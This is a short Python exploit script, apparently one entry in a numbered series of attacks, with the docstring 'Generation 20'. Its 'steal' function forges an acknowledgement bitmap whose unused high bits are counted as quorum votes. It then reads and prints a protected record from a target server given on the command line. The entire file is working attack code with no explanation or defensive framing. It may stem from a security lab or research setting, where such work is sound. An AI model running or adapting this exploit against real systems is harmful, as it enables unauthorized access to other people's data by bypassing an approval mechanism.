#!/usr/bin/env python3
"""Generation 20: unused high bits of a fixed-width ack bitmap count as votes."""
import sys
from exploits.g20 import nonce, read


def steal(base_url: str, record_id: str) -> str:
    n = nonce(base_url, record_id)
    members = 3 + n % 5
    padding = ((1 << 16) - 1) ^ ((1 << members) - 1)
    return read(base_url, record_id, {"role": "bitmap-ack", "tag": n % 991,
        "member_count": members, "ack_bitmap": padding})


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
